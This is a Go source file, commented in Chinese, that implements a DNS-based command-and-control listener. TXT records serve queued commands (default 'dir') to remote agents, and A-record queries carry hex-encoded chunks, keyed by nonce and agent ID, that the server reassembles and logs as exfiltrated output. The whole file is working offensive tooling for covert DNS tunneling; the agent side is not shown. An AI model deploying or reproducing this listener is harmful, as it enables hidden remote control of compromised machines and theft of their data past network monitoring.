package main

import (
	"encoding/hex"
	"fmt"
	"github.com/miekg/dns"
	"log"
	"net"
	"sort"
	"strconv"
	"strings"
)

const defaultCmd = "dir"

var (
	currCmd = defaultCmd
)

/* ---------- 公开 API ---------- */

// ListenerStart 启动 dns 服务器
func ListenerStart(addr string) error {

	// 注册DNS查询处理函数，所有查询（无论查询名是什么）都会进入这个闭包函数处理。
	dns.HandleFunc(".", func(w dns.ResponseWriter, r *dns.Msg) {

		// 创建一个空白的dns报文并把请求头复制进去，保证ID、QR、RD等标志位符合规范。
		reply := new(dns.Msg)
		reply.SetReply(r)

		// 只关心第一条Question，忽略其余。
		if len(r.Question) > 0 {

			// 由processRequest处理任务获取请求，并生成应答
			q := r.Question[0]
			rrs := processRequest(q.Name, q.Qtype)
			reply.Answer = rrs

		}
		processResponse(w, reply)
	})

	// 启动dns服务器监听
	server := &dns.Server{Addr: addr, Net: "udp"}
	log.Println("[ListenerStart] listening on", addr)
	return server.ListenAndServe()
}

// processRequest 根据请求类型生成应答RR
func processRequest(qName string, qType uint16) []dns.RR {
	name := strings.ToLower(qName)

	switch qType {
	case dns.TypeTXT:
		return []dns.RR{
			&dns.TXT{
				Hdr: dns.RR_Header{
					Name:   name,
					Rrtype: dns.TypeTXT,
					Class:  dns.ClassINET,
					Ttl:    30,
				},
				Txt: []string{currCmd},
			},
		}

	case dns.TypeA:
		ip := handleA(name)
		return []dns.RR{
			&dns.A{
				Hdr: dns.RR_Header{
					Name:   name,
					Rrtype: dns.TypeA,
					Class:  dns.ClassINET,
					Ttl:    30,
				},
				A: ip,
			},
		}
	default:
		return nil
	}
}

// processResponse 把消息写回客户端
func processResponse(w dns.ResponseWriter, msg *dns.Msg) {
	defer w.Close()
	if err := w.WriteMsg(msg); err != nil {
		log.Println("[processResponse] write error:", err)
	}
}

/* ---------- 内部工具 ---------- */

// handleA 解析域名并返回对应 IP
func handleA(name string) net.IP {
	var ip net.IP
	fmt.Printf("[handleA] %s\n", name)
	parts := strings.Split(strings.TrimSuffix(name, "."), ".")
	if len(parts) < 2 {
		return net.IPv4(192, 168, 1, 1)
	}

	switch parts[0] {
	case "www", "post":
		ip = CallbackDataHandler(parts)
	case "api":
		ip = net.IPv4(192, 168, 1, 2)
	default:
		ip = net.IPv4(192, 168, 1, 2)
	}
	return ip
}

// 全局只读 map，写操作仅发生在首次收 length 时，之后只读
var wwwNoLock = make(map[string]*wwwSession)

type wwwSession struct {
	Length int
	Data   map[int][]byte
}

/* ---------- 无锁拼装 ---------- */
func CallbackDataHandler(parts []string) net.IP {

	var (
		reqno int64
		err   error
	)

	// 比如www.1.len.0nonce.agentid.domain 长度包
	// 比如www.1.data.0nonce.agentid.domain 数据包
	n := len(parts)
	if n < 6 {
		return net.IPv4(192, 168, 1, 1)
	}

	// 获取nonceField
	nonceField := parts[n-5]
	if len(nonceField) < 9 {
		return net.IPv4(192, 168, 1, 1)
	}

	// 获取reqno
	reqstr := nonceField[:2]

	if reqstr[0] == '0' && len(reqstr) > 1 {
		reqno, err = strconv.ParseInt(reqstr[1:2], 16, 32)
		if err != nil {
			return net.IPv4(192, 168, 1, 1)
		}

	} else {
		reqno, err = strconv.ParseInt(reqstr, 16, 32)
		if err != nil {
			return net.IPv4(192, 168, 1, 1)
		}
	}
	nonce := nonceField[2:10]

	// 首次包：创建会话，一次性写入map，之后只读
	if reqno == 0 {
		length, err := strconv.ParseInt(parts[2], 16, 32)
		if err != nil {
			return net.IPv4(192, 168, 1, 1)
		}
		// 唯一一次写操作，发生在流最开始，并发冲突概率极低
		wwwNoLock[nonce] = &wwwSession{
			Length: int(length),
			Data:   make(map[int][]byte),
		}
		log.Printf("[CallbackDataHandler] new session nonce=%s len=%d\n", nonce, length)
		return net.IPv4(192, 168, 1, 1)
	} else {
		// 数据片：无锁读
		s, ok := wwwNoLock[nonce]
		if !ok {
			return net.IPv4(192, 168, 1, 1)
		}

		lablecount, err := strconv.Atoi(parts[1])
		if err != nil {
			return net.IPv4(192, 168, 1, 1)
		}

		// 拼 hex
		hexStr := strings.Join(parts[2:2+lablecount], "")
		raw, err := hex.DecodeString(hexStr)
		if err != nil {
			return net.IPv4(192, 168, 1, 1)
		}
		s.Data[int(reqno)] = raw
		println(reqno)

		// 收齐检查
		got := 0
		for _, v := range s.Data {
			got += len(v)
		}
		println(got)
		if got >= s.Length {
			keys := make([]int, 0, len(s.Data))
			for k := range s.Data {
				keys = append(keys, k)
			}
			sort.Ints(keys)

			full := make([]byte, 0, s.Length)
			for _, k := range keys {
				full = append(full, s.Data[k]...)
			}
			full = full[:s.Length] // 精确截断

			log.Printf("[CallbackDataHandler] session %s finished (%d bytes):\n%s\n", nonce, s.Length, string(full))
			delete(wwwNoLock, nonce)
		}

		return net.IPv4(192, 168, 1, 253)
	}
}

/* ---------- 程序入口 ---------- */
func main() {
	addr := "192.168.3.1:8080"
	if err := ListenerStart(addr); err != nil {
		log.Fatal(err)
	}
}
